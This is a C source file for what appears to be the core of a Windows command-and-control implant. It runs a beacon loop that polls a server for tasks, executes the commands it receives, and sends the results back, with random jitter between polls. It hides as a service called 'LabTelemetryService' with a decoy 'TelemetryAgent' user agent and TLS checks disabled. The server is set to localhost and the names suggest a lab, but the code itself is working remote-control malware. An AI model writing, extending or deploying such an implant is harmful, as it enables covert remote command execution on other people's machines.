#include "../include/transport.h"
#include "../include/service.h"
#include "../include/dispatcher.h"
#include <windows.h>
#include <bcrypt.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "bcrypt.lib")

typedef struct {
    const wchar_t* poll_path;
    const wchar_t* result_path;
    DWORD base_delay_sec;
    DWORD jitter_percent;
} BeaconLoopConfig;

static DWORD ComputeJitterMs(DWORD base_sec, DWORD jitter_pct) {
    if (base_sec == 0) return 1000;
    if (jitter_pct > 90) jitter_pct = 90;

    ULONG rng = 0;
    if (BCryptGenRandom(NULL, (PUCHAR)&rng, sizeof(rng), BCRYPT_USE_SYSTEM_PREFERRED_RNG) != 0) {
        return base_sec * 1000;
    }

    DWORD delta = (base_sec * jitter_pct) / 100;
    DWORD min_sec = (base_sec > delta) ? (base_sec - delta) : 1;
    DWORD max_sec = base_sec + delta;
    DWORD span = (max_sec - min_sec) + 1;

    return (min_sec + (rng % span)) * 1000;
}

static void BeaconWorker(HANDLE stop_event, void* user_ctx) {
    BeaconLoopConfig* cfg = (BeaconLoopConfig*)user_ctx;
    if (!cfg) return;

    char cmd_buf[256];
    char out_buf[1024];

    while (TRUE) {
        if (WaitForSingleObject(stop_event, 0) == WAIT_OBJECT_0) {
            break;
        }

        cmd_buf[0] = '\0';
        out_buf[0] = '\0';

        if (Transport_PollCommand(cfg->poll_path, cmd_buf, sizeof(cmd_buf)) && cmd_buf[0] != '\0') {
            CommandStatus st = Dispatcher_Execute(cmd_buf, out_buf, sizeof(out_buf));
            char task_meta[64];
            snprintf(task_meta, sizeof(task_meta), "status=%d", (int)st);
            Transport_SendResult(cfg->result_path, task_meta, out_buf);
        }

        DWORD wait_ms = ComputeJitterMs(cfg->base_delay_sec, cfg->jitter_percent);
        if (WaitForSingleObject(stop_event, wait_ms) == WAIT_OBJECT_0) {
            break;
        }
    }

    Transport_Cleanup();
}

int wmain(void) {
    TransportConfig net_cfg = {
        .host = L"127.0.0.1",
        .port = 8443,
        .user_agent = L"TelemetryAgent/1.0",
        .timeout_ms = 5000,
        .verify_tls = false
    };

    BeaconLoopConfig loop_cfg = {
        .poll_path = L"/api/v1/task",
        .result_path = L"/api/v1/result",
        .base_delay_sec = 30,
        .jitter_percent = 25
    };

    if (!Transport_Init(&net_cfg)) {
        return 1;
    }

    if (!Service_Run(L"LabTelemetryService", BeaconWorker, &loop_cfg)) {
        Transport_Cleanup();
        return 1;
    }

    return 0;
}
